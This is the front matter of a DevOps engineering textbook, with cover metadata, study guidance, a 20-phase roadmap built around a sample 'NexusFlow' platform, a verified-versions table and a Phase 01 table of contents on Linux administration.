<!-- SOURCE: chapters/00_front_matter/01_cover_and_metadata.md -->

# Modern DevOps Engineering: Complete Industry-Level Guide for Software Developers and AI Engineers

## From Beginner to Advanced: 20 Phases, Industry Projects, and Enterprise Production Engineering

---

| Metadata | Value |
| :--- | :--- |
| **Title** | Modern DevOps Engineering: Complete Industry-Level Guide for Software Developers and AI Engineers |
| **Edition** | 1.0 *(Complete Edition — All 20 Phases Consolidated)* |
| **Last Updated** | December 24, 2026 |
| **Consolidated PDF Deliverable** | `Modern_DevOps_Software_AI_Engineering_Complete_Guide.pdf` |
| **Primary Application Track** | **NexusFlow** — Java 25 LTS / Spring Boot 4.2.x Microservices + React/Angular Frontend |
| **AI & Data Application Track** | **NexusFlow AI** — Python 3.14.x (3.13 fallback) / FastAPI 0.168.x + MLflow + vLLM + RAG + Multi-Agent Ops |
| **Primary Linux Baseline** | Ubuntu 26.04 LTS (*Resolute Raccoon*) & Ubuntu 24.04 LTS (*Noble Numbat*), cross-referenced with RHEL 10.3, Debian 13.8, and Alpine 3.25.1 |
| **License & Copyright** | © 2026 Modern DevOps Engineering Guide Project. Code samples provided for educational and enterprise reference use; review and adapt security controls before production deployment. |

---

> **Release Notice (Edition 1.0 — Complete):** All **20 phases** (Linux fundamentals through Enterprise Production Engineering & Final Capstone), 20 companion projects, Progressive Glossary, and Official References are consolidated in this single reference manual.

## About the Authors & Engineering Perspective

This guide is written from the vantage point of Principal DevOps, Staff Platform, Cloud Architecture, Site Reliability Engineering (SRE), MLOps, LLMOps, and AgentOps teams operating high-availability enterprise systems. Every chapter avoids superficial command cheat sheets and instead emphasizes:

- **Internal mechanics:** how the kernel, runtime, network stack, scheduler, or control plane actually executes underneath the abstraction.
- **Architectural trade-offs:** why one engineering team chooses `systemd` timers over `cron`, Ubuntu over Alpine, GitHub Actions over Jenkins, or EKS over self-managed Kubernetes.
- **Production failure modes:** what actually pages an on-call engineer at 03:00 and how to triage it systematically without guesswork.
- **End-to-end delivery:** every phase culminates in an executable, progressive industry project mapped onto a single evolving reference platform (**NexusFlow**).

## Version Verification & Accuracy Policy

Software, cloud APIs, and AI tooling evolve rapidly. Every version-sensitive claim in this book follows strict hygiene:

1. **Explicitly pinned baselines:** Every phase lists the exact OS, kernel, runtime, CLI, and library versions targeted by its code and configuration examples.
2. **No invented flags or deprecated APIs:** Commands reflect current upstream documentation as of December 2026 (for example, Linux 6.6+ EEVDF scheduling, Ubuntu 24.04+/26.04+ `ssh.socket` activation, OpenSSH 10.x post-quantum key exchange and DSA removal, and Ubuntu 26.04's switch to `chrony` as default time sync daemon).
3. **Executable project companion:** Source listings match real files under `projects/phase-XX-*/`. Phase 01 shell scripts are syntax-checked and unit-tested locally with GNU Bash 5.3.20; Linux-host-specific integration checks (e.g., `systemd-analyze`, `sshd -t`, LVM) are clearly labeled for execution inside an Ubuntu 26.04 / 24.04 VM or container.
4. **Compatibility notes:** Where production fleets still run prior LTS releases (e.g., Ubuntu 24.04 LTS or RHEL 9.9), behavioral differences are called out explicitly so you never break a legacy host while learning modern defaults.

---

<!-- SOURCE: chapters/00_front_matter/02_how_to_use_this_book.md -->

# How to Use This Book

## Who This Book Is For

Whether you are a **Java/Spring Boot backend engineer** wanting to own production deployments, a **Python/FastAPI AI engineer** moving models and agents off laptops into GPU clusters, a **full-stack/frontend engineer** bridging CI/CD gaps, or an aspiring **DevOps/Platform/SRE/MLOps/LLMOps engineer**, the progression assumes only basic programming literacy (variables, loops, functions, HTTP requests, and reading code). Infrastructure, networking, security, and AI operations depth are built step by step.

## The Nine-Part Teaching Blueprint (A–I)

Every major topic in all 20 phases follows a consistent engineering lens so you build repeatable mental models:

| Section | Purpose | What You Will Take Away |
| :--- | :--- | :--- |
| **A. Fundamentals** | Concepts & internals | What it is, why it exists, how it works internally, and when **not** to use it |
| **B. Architecture** | Visual systems design | Component, internal, data-flow, lifecycle, deployment, and security diagrams (Mermaid) |
| **C. Technical Implementation** | Hands-on execution | Verified versions, installation steps, directory trees, complete runnable configs and code |
| **D. Industry-Level Application** | Organizational context | How startups, SaaS, FinTech, enterprises, microservices, and AI teams operate it differently |
| **E. Trade-Off Analysis** | Engineering judgment | Pros, cons, alternatives, performance, reliability, security, ops complexity, and cost matrices |
| **F. Troubleshooting** | Incident response | Common failures, root causes, diagnostic commands, logs, recovery playbooks, and prevention |
| **G. Production Best Practices** | Day-2 readiness | Security, HA, fault tolerance, scaling, performance, automation, cost, and maintainability |
| **H. Practical Exercises** | Active mastery | Graded beginner, intermediate, and advanced lab drills |
| **I. Interview Preparation** | Career readiness | Fundamental to architecture-design Q&A with thorough, production-grounded answers |

## Visual Callouts & Conventions

- `>` **Production Warning / Caution:** Highlights destructive commands, lockout risks, or security pitfalls.
- `>` **Legacy vs. Modern Shift:** Calls out defaults that changed in recent LTS releases (e.g., `crontab` vs. `systemd` timers, CFS vs. EEVDF, `sshd.service` vs. `ssh.socket`, `iptables` vs. `nftables`).
- **Command prompt conventions:**
  - `$ command` — run as an unprivileged regular user (preferred default).
  - `# command` or `$ sudo command` — requires elevated root privileges; always verify target host and path first.
  - `(local)$` — run on your workstation (macOS, Linux, or Windows PowerShell / Git Bash).
- **Placeholder convention:** Example IP addresses follow **RFC 5737** documentation ranges (`192.0.2.0/24`, `198.51.100.0/24`, `203.0.113.0/24`) and **RFC 1918** private lab ranges (`10.20.0.0/16`). Example domains use `.example` (`nexusflow.example`, RFC 2606).

## Recommended Lab Environment Setup

For Phases 01–05, keep a disposable Linux virtual machine so you can safely simulate disk exhaustion, broken `fstab` entries, firewall rules, and SSH lockouts without endangering a production host or your workstation OS.

| Option | Host OS | Best For | Key Setup Note |
| :--- | :--- | :--- | :--- |
| **Multipass** (`ubuntu:26.04` / `24.04`) | Windows, macOS, Linux | Fastest clean Ubuntu LTS VMs with full `systemd` | `multipass launch 26.04 --name nexus-lab-01 --cpus 2 --memory 4G --disk 25G` |
| **WSL2 (Ubuntu 24.04/26.04)** | Windows 11/10 | Quick shell, Bash, Python, and `systemd` practice | Enable `systemd=true` in `/etc/wsl.conf`; limited block-device/LVM emulation |
| **Vagrant + VirtualBox / libvirt** | All | Multi-node labs (Ansible in Phase 05, HA proxies in Phase 02) | Reproducible snapshots before destructive troubleshooting labs |
| **Cloud Free/Low-Cost VM (AWS EC2)** | Any | Real IAM, security groups, EBS volumes, and SSH latency | Stop instances after labs; attach budget alerts; keep SSH locked to your IP |
| **Docker container** | Any | Fast Bash/file/package drills only | **Not** a full VM: lacks an independent kernel, hardware block devices, and usually PID 1 `systemd` |

> **Safety Rule:** Never run `rm -rf`, `mkfs`, `dd`, `fdisk`/`parted`, `chmod -R`, or SSH hardening scripts directly on a workstation or remote production server until you have verified them on a disposable snapshot-backed lab VM and kept an active recovery shell open.

## Recommended Study Rhythm per Phase

1. **Read & trace diagrams (Sections A–B):** Explain the data flow or kernel path in your own words without looking at the page.
2. **Type and run commands (Section C):** Observe outputs, inspect exit codes (`echo $?`), and intentionally read `man` pages.
3. **Internalize engineering judgment (Sections D–G):** Compare trade-offs for your current workplace or target role.
4. **Build the industry project completely:** Reproduce the directory layout, run automated tests, and execute the **failure simulation** exercises — breaking and recovering the system teaches more than happy-path installs.
5. **Complete exercises & verbalize interview answers (Sections H–I):** Treat scenario questions as mock design reviews.

---

<!-- SOURCE: chapters/00_front_matter/03_learning_roadmap.md -->

# Complete 20-Phase Learning Roadmap

## The Evolving Reference Platform: NexusFlow

Rather than presenting 20 disconnected tutorials, this book builds one realistic enterprise platform—**NexusFlow** (an order, billing, knowledge, and AI operations SaaS)—across all 20 phases. Each phase solves a concrete scaling, delivery, security, or AI-operations bottleneck introduced by the previous phase.

```mermaid
flowchart LR
    subgraph F["Stage 1: Foundations (Phases 01-05)"]
        P01["P01: Linux & OS"] --> P02["P02: Networking & Nginx"]
        P02 --> P03["P03: Git & GitHub"]
        P03 --> P04["P04: Bash & Python Auto"]
        P04 --> P05["P05: Ansible Config Mgmt"]
    end

    subgraph C["Stage 2: CI/CD & Containers (Phases 06-09)"]
        P06["P06: Maven/Gradle & Tests"] --> P07["P07: GitHub Actions Deep Dive"]
        P07 --> P08["P08: Enterprise Jenkins"]
        P08 --> P09["P09: Docker & Compose"]
    end

    subgraph I["Stage 3: Cloud, K8s & GitOps (Phases 10-13)"]
        P10["P10: Terraform IaC"] --> P11["P11: AWS Cloud Arch"]
        P11 --> P12["P12: Kubernetes & EKS"]
        P12 --> P13["P13: GitOps & Argo CD"]
    end

    subgraph O["Stage 4: Reliability & Security (Phases 14-15)"]
        P14["P14: Observability & SLOs"] --> P15["P15: DevSecOps & Supply Chain"]
    end

    subgraph A["Stage 5: MLOps, LLMOps & AgentOps (Phases 16-20)"]
        P16["P16: MLOps Training"] --> P17["P17: ML Serving & Drift"]
        P17 --> P18["P18: LLMOps & vLLM"]
        P18 --> P19["P19: RAG & AI Agents"]
        P19 --> P20["P20: Enterprise Capstone"]
    end

    P05 --> P06
    P09 --> P10
    P13 --> P14
    P15 --> P16
```

## Phase-by-Phase Progression Matrix

| Phase | Title | Core Focus | Progressive NexusFlow Deliverable | Status |
| :--- | :--- | :--- | :--- | :--- |
| **01** | Linux Administration & OS Fundamentals | Kernel, FHS, permissions, processes, EEVDF, cgroups v2, LVM, `systemd`, OpenSSH 10.x/9.6, logs, cron/timers, Bash 5.3 | Hardened single Linux compute node + **NexusOps Admin & Automation Toolkit** | **Completed** |
| **02** | Computer Networking for Software & AI Engineers | OSI/TCP-IP, CIDR, DNS, TLS, NAT, firewalls, proxies, `tcpdump` | Nginx TLS reverse proxy & LB fronting multiple Spring Boot services | **Completed** |
| **03** | Git, GitHub & Professional Workflows | Internals, branching, trunk-based vs GitFlow, PRs, hooks, SemVer | Team GitHub governance, branch protection, and release workflow | **Completed** |
| **04** | Bash, Python & Infrastructure Automation | Robust scripting, APIs, JSON/YAML, backups, health checks | Automated server maintenance & backup toolkit (Bash + Python) | **Completed** |
| **05** | Ansible & Configuration Management | Agentless SSH automation, roles, Jinja2, Vault, dynamic inventory, Molecule | Multi-node Linux fleet provisioning matching Phase 01–02 baseline | **Completed** |
| **06** | Build Automation & Application Testing | Maven/Gradle, JUnit/TestNG, integration/API tests, SonarQube, SCA | Spring Boot 4.2 multi-module CI build & quality gate system | **Completed** |
| **07** | GitHub Actions — Complete CI/CD Engineering | Deep dive: triggers, matrices, reusable workflows, Docker, OIDC/AWS, K8s, security, vs Jenkins | 8 CI/CD pipelines spanning Java, Python, Frontend, AI, Docker, AWS, K8s, Terraform | **Completed** |
| **08** | Jenkins & Enterprise CI/CD Engineering | Controller/agents, declarative/scripted pipelines, shared libraries, K8s agents | Enterprise Jenkins pipeline for Spring Boot microservices | **Completed** |
| **09** | Docker & Container Engineering | Layers, multi-stage, BuildKit, networking, volumes, Compose, scanning | Containerized Spring Boot + PostgreSQL + Redis + Kafka + Nginx stack | **Completed** |
| **10** | Terraform & Infrastructure as Code | Modules, remote state/locking, workspaces, drift, testing, CI/CD | Reusable AWS Terraform module suite with remote state & policy checks | **Completed** |
| **11** | AWS Cloud Engineering | IAM, VPC, ALB/NLB, ASG, RDS, Route 53, ECR/ECS/EKS, Lambda, KMS, FinOps | Highly available full-stack NexusFlow deployment on AWS | **Completed** |
| **12** | Kubernetes & Advanced Orchestration | Control plane, pods/deployments, StatefulSets, HPA/VPA, Helm, RBAC, NetworkPolicies, EKS | Production Spring Boot microservices running on Amazon EKS | **Completed** |
| **13** | GitOps & Modern Deployment Engineering | Desired state, Argo CD, Kustomize/Helm, progressive delivery, rollbacks | GitHub + Argo CD multi-environment Kubernetes delivery loop | **Completed** |
| **14** | Monitoring, Logging & Observability | Prometheus/PromQL, Grafana, Alertmanager, ELK, Loki, OTel, Jaeger, SLIs/SLOs | Unified metrics, logs, tracing, and SLO alerting platform | **Completed** |
| **15** | DevSecOps & Supply Chain Security | SAST/DAST/SCA, Trivy, Checkov, Vault, SBOM, Cosign, Policy as Code | Hardened end-to-end DevSecOps pipeline & runtime security gates | **Completed** |
| **16** | MLOps Fundamentals & ML Infrastructure | DVC, MLflow, feature engineering, Airflow/Kubeflow, PyTorch/Scikit-learn | Automated ML training & experiment tracking pipeline (fraud/churn) | **Completed** |
| **17** | ML Model Serving, Inference & Monitoring | FastAPI, BentoML, KServe, TorchServe, GPU serving, drift, Evidently AI | Production ML inference API with drift detection & retraining hooks | **Completed** |
| **18** | LLMOps & Generative AI Infrastructure | Ollama, Hugging Face, vLLM, quantization, KV cache, routing, rate limits, FinOps | Scalable multi-model LLM gateway with GPU monitoring & token cost tracking | **Completed** |
| **19** | RAG Systems, AI Agents & AgentOps | Qdrant/pgvector, hybrid search, reranking, LangGraph, Spring AI, Temporal, Langfuse | Production multi-agent RAG platform with tracing, guardrails & prompt-injection defense | **Completed** |
| **20** | Enterprise Production Engineering Capstone | HA, DR, backups, incident ops, SLOs, FinOps across full software + AI stack | Complete **NexusFlow Enterprise AI Engineering Platform** | **Completed** |

## Dependency Continuity Rule

Every project inherits invariants established in earlier phases:
- **Linux baseline (Phase 01)** — non-root service accounts, least-privilege `sudoers`, hardened OpenSSH, `systemd` sandboxing, persistent `journald`, and automated health probes — reappears inside **Ansible roles (Phase 05)**, **EC2 AMIs (Phase 11)**, **container user IDs & read-only filesystems (Phase 09)**, and **Kubernetes `securityContext` + Pod Security Standards (Phase 12 & 15)**.
- **Exit-code contracts and structured JSON health outputs (Phase 01)** evolve into **Prometheus exporters and readiness probes (Phases 12 & 14)** and **agent/LLM telemetry (Phases 18–19)**.

---

<!-- SOURCE: chapters/00_front_matter/04_technology_landscape.md -->

# Technology Landscape and Verified Version Baseline

## Enterprise Platform Layer Architecture

Modern software delivery and AI engineering share one unified operational substrate: Linux hosts, networks, containers, orchestrators, observability, and security governance. AI workloads add GPU scheduling, large artifact versioning, token-level telemetry, non-deterministic evaluation, and prompt-security boundaries—not a replacement for core DevOps fundamentals.

```mermaid
flowchart TB
    subgraph L6["AI, ML, LLM & Agent Layer (Phases 16-19)"]
        AI1["MLflow / DVC / Airflow / Kubeflow"]
        AI2["FastAPI / BentoML / KServe / vLLM / Ollama"]
        AI3["Qdrant / pgvector / LangGraph / Spring AI / Temporal / Langfuse"]
    end

    subgraph L5["Application & Data Layer (Phases 06, 09, 11-12, 20)"]
        APP1["Java 25 / Spring Boot 4.2 Microservices"]
        APP2["React / Angular Web Frontend"]
        APP3["PostgreSQL / Redis / Kafka / Object Storage"]
    end

    subgraph L4["Observability & Security Layer (Phases 14-15)"]
        OBS["Prometheus / Grafana / Loki / ELK / OTel / Jaeger"]
        SEC["Vault / KMS / Trivy / Checkov / SBOM / Cosign / OPA"]
    end

    subgraph L3["Delivery & Orchestration Layer (Phases 03, 06-09, 12-13)"]
        CICD["Git / GitHub Actions / Jenkins / Maven / Gradle"]
        ORCH["Docker / BuildKit / Kubernetes / Amazon EKS / Helm / Argo CD"]
    end

    subgraph L2["Cloud, IaC & Automation Layer (Phases 04-05, 10-11)"]
        IAC["Bash / Python / Ansible / Terraform / AWS"]
    end

    subgraph L1["Operating System & Networking Substrate (Phases 01-02)"]
        OS["Linux Kernel (EEVDF, cgroups v2, namespaces, ext4/XFS) / systemd / OpenSSH / TCP-IP / Nginx"]
    end

    L6 --> L5
    L5 --> L4
    L5 --> L3
    L4 --> L3
    L3 --> L2
    L2 --> L1
```

## Verified Baseline Versions (December 2026)

Every phase verifies its own tool versions before authoring code. The table below anchors the foundational versions verified as of **December 2026** for Phase 01 and our recurring NexusFlow application tracks:

| Category | Technology | Verified Baseline Version | Notes / Lifecycle |
| :--- | :--- | :--- | :--- |
| **Primary Linux OS** | Ubuntu 26.04 LTS (*Resolute Raccoon*) | GA released Apr 2026 (Kernel 7.0, systemd 259, OpenSSH 10.2p1, Bash 5.3.9, Chrony 4.8) | Standard support to 2031 (10 yrs w/ Pro ESM); **Chrony** replaces `systemd-timesyncd` on fresh installs |
| **Secondary Linux OS** | Ubuntu 24.04 LTS (*Noble Numbat*) | Active enterprise LTS (Kernel 6.8 GA / HWE 6.14+, systemd 255.4, OpenSSH 9.6p1, Bash 5.2.21) | Standard support to May 2029; `ssh.socket` socket activation default |
| **Enterprise RPM OS** | Red Hat Enterprise Linux (RHEL) | **10.3** (Nov 2026; Kernel 6.12.0 series, OpenSSH 9.9, Image Mode `bootc`); **9.9** legacy branch | FIPS & post-quantum crypto integration; `dnf`/`rpm`, SELinux enforcing |
| **Upstream Deb OS** | Debian | **13.8** (*Trixie*, Nov 2026; Kernel 6.12 LTS, systemd 257, OpenSSH 10.0p1, Bash 5.2.37) | Dominant base for official Docker images and minimalist servers |
| **Container Base OS** | Alpine Linux | **3.25.1** (Dec 2026) | `musl libc`, BusyBox, **OpenRC** (no `systemd`) — small image footprint |
| **Upstream Kernel LTS** | Linux Kernel | **7.3 LTS** (maintained through Oct 2028) | Note distros often track earlier LTS trees (e.g., 6.12 on Debian 13/RHEL 10) |
| **Init / Service Manager** | `systemd` | v259 (Ubuntu 26.04) / v255.4 (Ubuntu 24.04) / v257 (Debian 13); upstream latest **v263** | v263 (Dec 2026) introduces initial Rust components & experimental PTY broker |
| **Remote Access** | OpenSSH | 10.2p1 (Ubuntu 26.04), 10.0p1 (Debian 13), 9.9 (RHEL 10), 9.6p1 (Ubuntu 24.04); upstream **10.6p2** | 10.0+ removes DSA (`ssh-dss`), defaults to `mlkem768x25519-sha256`, splits `sshd-auth` |
| **Shell** | GNU Bash | 5.3.x (5.3.9 in Ubuntu 26.04; local script validator GNU Bash 5.3.20) | Adds `${ cmd; }` current-shell substitution & C23 conformance |
| **Backend Runtime** | Java & Spring Boot | **Java 25 LTS** + **Spring Boot 4.2.x** (Spring Framework 7.0) | Recurring **NexusFlow** microservices stack (introduced Phase 02+) |
| **AI Service Runtime** | Python & FastAPI | **Python 3.14.x** (3.13 fallback for lagging ML wheels) + **FastAPI 0.168.x** + `uv` | Recurring **NexusFlow AI** stack (introduced Phase 04/07/16+) |

## Why Every Software & AI Engineer Must Master Linux First

Even in serverless, managed-Kubernetes, and hosted-LLM organizations, **every production failure eventually lands on Linux**:

- A **Spring Boot JVM container** gets killed silently with exit code `137` — that is Linux **cgroup v2 memory accounting + the kernel OOM killer**, not a Java bug.
- A **FastAPI / vLLM GPU pod** fails to start or loses throughput — that is **`/dev/nvidia*` device permissions, hugepages, page-cache thrashing, shared memory (`/dev/shm`), CPU pinning, or NUMA locality**.
- A **GitHub Actions runner or Jenkins agent** stalls mid-pipeline — that is **inode exhaustion (`df -i`), orphaned background processes, or `ulimit -n` open file descriptor exhaustion**.
- A **Kubernetes Worker Node** flips to `NotReady` — that is **`kubelet.service` under `systemd`, `journalctl` kernel messages, overlayfs disk pressure, or NTP/Chrony clock skew** breaking TLS certificates and `etcd` leases.

Mastering Phase 01 converts infrastructure from a black box into a transparent, debuggable engineering system.

---

# Table of Contents

> **Edition:** 1.0 (Complete — All 20 Phases Consolidated)  
> **Completed Phases:** 20 / 20  
> **Last Updated:** 2026-12-24  
> **Final Consolidated PDF Target:** `Modern_DevOps_Software_AI_Engineering_Complete_Guide.pdf` (READY)

- [Modern DevOps Engineering: Complete Industry-Level Guide for Software Developers and AI Engineers](#modern-devops-engineering-complete-industry-level-guide-for-software-developers-and-ai-engineers)
  - [From Beginner to Advanced: 20 Phases, Industry Projects, and Enterprise Production Engineering](#from-beginner-to-advanced-20-phases-industry-projects-and-enterprise-production-engineering)
  - [About the Authors & Engineering Perspective](#about-the-authors-engineering-perspective)
  - [Version Verification & Accuracy Policy](#version-verification-accuracy-policy)
- [How to Use This Book](#how-to-use-this-book)
  - [Who This Book Is For](#who-this-book-is-for)
  - [The Nine-Part Teaching Blueprint (A–I)](#the-nine-part-teaching-blueprint-ai)
  - [Visual Callouts & Conventions](#visual-callouts-conventions)
  - [Recommended Lab Environment Setup](#recommended-lab-environment-setup)
  - [Recommended Study Rhythm per Phase](#recommended-study-rhythm-per-phase)
- [Complete 20-Phase Learning Roadmap](#complete-20-phase-learning-roadmap)
  - [The Evolving Reference Platform: NexusFlow](#the-evolving-reference-platform-nexusflow)
  - [Phase-by-Phase Progression Matrix](#phase-by-phase-progression-matrix)
  - [Dependency Continuity Rule](#dependency-continuity-rule)
- [Technology Landscape and Verified Version Baseline](#technology-landscape-and-verified-version-baseline)
  - [Enterprise Platform Layer Architecture](#enterprise-platform-layer-architecture)
  - [Verified Baseline Versions (December 2026)](#verified-baseline-versions-december-2026)
  - [Why Every Software & AI Engineer Must Master Linux First](#why-every-software-ai-engineer-must-master-linux-first)
- [Phase 01 — Linux Administration and Operating System Fundamentals](#phase-01-linux-administration-and-operating-system-fundamentals)
  - [1.1 Introduction to Linux and Distributions (Topics 1–2)](#11-introduction-to-linux-and-distributions-topics-12)
    - [A. Fundamentals](#a-fundamentals)
    - [B. Distribution Families Compared](#b-distribution-families-compared)
    - [C. Checking OS & Kernel Identity](#c-checking-os-kernel-identity)
  - [1.2 Linux Architecture: Kernel Space, User Space, and System Calls (Topics 3–4)](#12-linux-architecture-kernel-space-user-space-and-system-calls-topics-34)
    - [A. Fundamentals](#a-fundamentals-1)
    - [B. Architecture Diagram](#b-architecture-diagram)
    - [C. Observing Kernel Interactions](#c-observing-kernel-interactions)
  - [1.3 Shell, Terminal, TTY, and PTY (Topic 5)](#13-shell-terminal-tty-and-pty-topic-5)
    - [A. Fundamentals](#a-fundamentals-2)
    - [B. Checking Shell Type and Standard Streams](#b-checking-shell-type-and-standard-streams)
  - [1.4 The Linux Filesystem Hierarchy (FHS 3.0 + Modern `/usr` Merge) (Topic 6)](#14-the-linux-filesystem-hierarchy-fhs-30-modern-usr-merge-topic-6)
    - [A. Fundamentals](#a-fundamentals-3)
  - [1.5 File and Directory Operations, Inodes, and Links (Topic 7)](#15-file-and-directory-operations-inodes-and-links-topic-7)
    - [A. Internal Mechanics: Inodes, Dentries, Hard Links vs. Symbolic Links](#a-internal-mechanics-inodes-dentries-hard-links-vs-symbolic-links)
    - [C. Essential Daily Operations](#c-essential-daily-operations)
  - [1.6 Permissions, Ownership, Special Bits, ACLs, and LSMs (Topic 8)](#16-permissions-ownership-special-bits-acls-and-lsms-topic-8)
    - [A. POSIX DAC Model (Discretionary Access Control)](#a-posix-dac-model-discretionary-access-control)
    - [C. ACLs, Extended Attributes, and LSM Preview (AppArmor vs. SELinux)](#c-acls-extended-attributes-and-lsm-preview-apparmor-vs-selinux)
  - [1.7 Users, Groups, PAM, and Least-Privilege `sudo` (Topic 9)](#17-users-groups-pam-and-least-privilege-sudo-topic-9)
    - [A. Identity Files & Mechanics](#a-identity-files-mechanics)
    - [C. Creating Hardened Service & Human Accounts](#c-creating-hardened-service-human-accounts)
- [Phase 01 (Part 2) — Processes, CPU, Memory, cgroups v2, and Disk Management](#phase-01-part-2-processes-cpu-memory-cgroups-v2-and-disk-management)
  - [1.8 Process Management and Lifecycle (Topic 10)](#18-process-management-and-lifecycle-topic-10)
    - [A. Fundamentals](#a-fundamentals-4)
    - [B. Process States & Signal Lifecycle](#b-process-states-signal-lifecycle)
    - [C. Hands-On Process Inspection via `/proc` and CLI Tools](#c-hands-on-process-inspection-via-proc-and-cli-tools)
  - [1.9 CPU, Memory, OOM Killer, cgroups v2, and Namespaces (Topic 11)](#19-cpu-memory-oom-killer-cgroups-v2-and-namespaces-topic-11)
    - [A. CPU Scheduling: EEVDF and `sched_ext`](#a-cpu-scheduling-eevdf-and-sched_ext)
    - [B. Virtual Memory, Page Cache, Swap, and the OOM Killer](#b-virtual-memory-page-cache-swap-and-the-oom-killer)
    - [C. Namespaces & cgroups v2 (Your Bridge to Docker & Kubernetes)](#c-namespaces-cgroups-v2-your-bridge-to-docker-kubernetes)
  - [1.10 Disk Management, Filesystems, LVM, and `/etc/fstab` (Topic 12)](#110-disk-management-filesystems-lvm-and-etcfstab-topic-12)
    - [A. Storage Stack Architecture](#a-storage-stack-architecture)
    - [E. Filesystem Comparison (`ext4` vs. `XFS` vs. `btrfs`)](#e-filesystem-comparison-ext4-vs-xfs-vs-btrfs)
    - [C. Essential Disk Commands & Safe `/etc/fstab` Editing](#c-essential-disk-commands-safe-etcfstab-editing)
- [Phase 01 (Part 3) — `systemd`, Packages, OpenSSH, Logs, Cron/Timers, and Environment Variables](#phase-01-part-3-systemd-packages-openssh-logs-crontimers-and-environment-variables)
  - [1.11 `systemd` and Service Management (Topic 13)](#111-systemd-and-service-management-topic-13)
    - [A. Fundamentals](#a-fundamentals-5)
    - [B. Boot & Unit Lifecycle Architecture](#b-boot-unit-lifecycle-architecture)
    - [C. Production Commands & Hardened Spring Boot / App Unit](#c-production-commands-hardened-spring-boot-app-unit)
  - [1.12 Package Management and Supply-Chain Hygiene (Topic 14)](#112-package-management-and-supply-chain-hygiene-topic-14)
    - [A. Cross-Distro Package Manager Matrix](#a-cross-distro-package-manager-matrix)
  - [1.13 SSH and Remote Administration (Topic 15)](#113-ssh-and-remote-administration-topic-15)
    - [A. Cryptographic Handshake & Architecture](#a-cryptographic-handshake-architecture)
    - [C. Key Generation, Bastion `ProxyJump`, and Hardened `sshd_config.d`](#c-key-generation-bastion-proxyjump-and-hardened-sshd_configd)
  - [1.14 Log Management, `journalctl`, `rsyslog`, and Time Sync (Topic 16)](#114-log-management-journalctl-rsyslog-and-time-sync-topic-16)
    - [A. Logging Architecture](#a-logging-architecture)
    - [C. High-Signal `journalctl` & Time Verification Commands](#c-high-signal-journalctl-time-verification-commands)
  - [1.15 Cron Jobs vs. `systemd` Timers (Topic 17)](#115-cron-jobs-vs-systemd-timers-topic-17)
    - [A. Understanding Cron's Hidden Pitfalls](#a-understanding-crons-hidden-pitfalls)
    - [E. Trade-Off: `cron` vs. `systemd` Timers](#e-trade-off-cron-vs-systemd-timers)
  - [1.16 Environment Variables and Shell Startup Order (Topic 18)](#116-environment-variables-and-shell-startup-order-topic-18)
    - [A. Fundamentals](#a-fundamentals-6)
- [Phase 01 (Part 4) — Bash 5.3 Scripting Foundations and Linux Troubleshooting](#phase-01-part-4-bash-53-scripting-foundations-and-linux-troubleshooting)
  - [1.17 Bash Scripting for Production Automation (Topic 19)](#117-bash-scripting-for-production-automation-topic-19)
    - [A. Fundamentals](#a-fundamentals-7)
    - [C. Production-Grade Bash 5.3 Template](#c-production-grade-bash-53-template)
    - [Mandatory `set -euo pipefail` Gotchas (Read Carefully!)](#mandatory-set-euo-pipefail-gotchas-read-carefully)
    - [E. When to Stop Using Bash and Switch to Python (or Go)](#e-when-to-stop-using-bash-and-switch-to-python-or-go)
  - [1.18 Systematic Linux Troubleshooting Methodology (Topic 20)](#118-systematic-linux-troubleshooting-methodology-topic-20)
    - [A. Never Guess — Use the USE Method & 5-Minute Triage Ladder](#a-never-guess-use-the-use-method-5-minute-triage-ladder)
    - [B. Incident Triage Decision Flowchart](#b-incident-triage-decision-flowchart)
    - [F. Runbook: Top 10 Production Linux Failure Scenarios](#f-runbook-top-10-production-linux-failure-scenarios)
    - [The 60-Second Linux Triage Checklist (Keep Ready for On-Call)](#the-60-second-linux-triage-checklist-keep-ready-for-on-call)
- [Phase 01 (Part 5) — Industry Application, Trade-Off Analyses, and Production Best Practices](#phase-01-part-5-industry-application-trade-off-analyses-and-production-best-practices)
  - [1.19 Industry-Level Application (Section D)](#119-industry-level-application-section-d)
  - [1.20 Comprehensive Trade-Off Analyses (Section E)](#120-comprehensive-trade-off-analyses-section-e)
    - [E.1 Server OS Selection: Ubuntu LTS vs. Debian vs. RHEL vs. Alpine](#e1-server-os-selection-ubuntu-lts-vs-debian-vs-rhel-vs-alpine)
    - [E.2 Storage Filesystems: `ext4` vs. `XFS` vs. `btrfs`](#e2-storage-filesystems-ext4-vs-xfs-vs-btrfs)
    - [E.3 Remote Access Strategy: Static SSH Keys vs. SSH CA Certificates vs. AWS SSM](#e3-remote-access-strategy-static-ssh-keys-vs-ssh-ca-certificates-vs-aws-ssm)
    - [E.4 Service Manager: `systemd` vs. OpenRC (and `cron` vs. `systemd` Timers)](#e4-service-manager-systemd-vs-openrc-and-cron-vs-systemd-timers)
    - [E.5 Automation Language: Bash vs. Python](#e5-automation-language-bash-vs-python)
  - [1.21 Production Best Practices Checklist (Section G)](#121-production-best-practices-checklist-section-g)
    - [Security](#security)
    - [Reliability, Fault Tolerance & High Availability](#reliability-fault-tolerance-high-availability)
    - [Scalability, Performance & Cost Optimization](#scalability-performance-cost-optimization)
- [Phase 01 (Part 6) — Industry Project 01: NexusOps Linux Server Administration & Automation Toolkit](#phase-01-part-6-industry-project-01-nexusops-linux-server-administration-automation-toolkit)
  - [1. Business Scenario](#1-business-scenario)
  - [2. Business Problem](#2-business-problem)
  - [3. Project Objectives](#3-project-objectives)
  - [4. Functional Requirements](#4-functional-requirements)
  - [5. Non-Functional Requirements](#5-non-functional-requirements)
  - [6. Technology Selection](#6-technology-selection)
  - [7. Architecture Diagram](#7-architecture-diagram)
  - [8. Architecture Explanation](#8-architecture-explanation)
  - [9. Infrastructure Requirements](#9-infrastructure-requirements)
  - [10. Complete Folder Structure](#10-complete-folder-structure)
  - [11. Installation Instructions (Ubuntu 26.04 / 24.04 Lab VM)](#11-installation-instructions-ubuntu-2604-2404-lab-vm)
  - [12. Complete Source Code (Key Listings — Full Files in `projects/phase-01-linux-admin-toolkit/`)](#12-complete-source-code-key-listings-full-files-in-projectsphase-01-linux-admin-toolkit)
  - [13. Complete Configuration Files](#13-complete-configuration-files)
  - [14. Step-by-Step Implementation Order](#14-step-by-step-implementation-order)
  - [15. Execution Commands](#15-execution-commands)
  - [16. Testing and Validation](#16-testing-and-validation)
  - [17. Failure Simulation Drills](#17-failure-simulation-drills)
  - [18. Troubleshooting the Toolkit Itself](#18-troubleshooting-the-toolkit-itself)
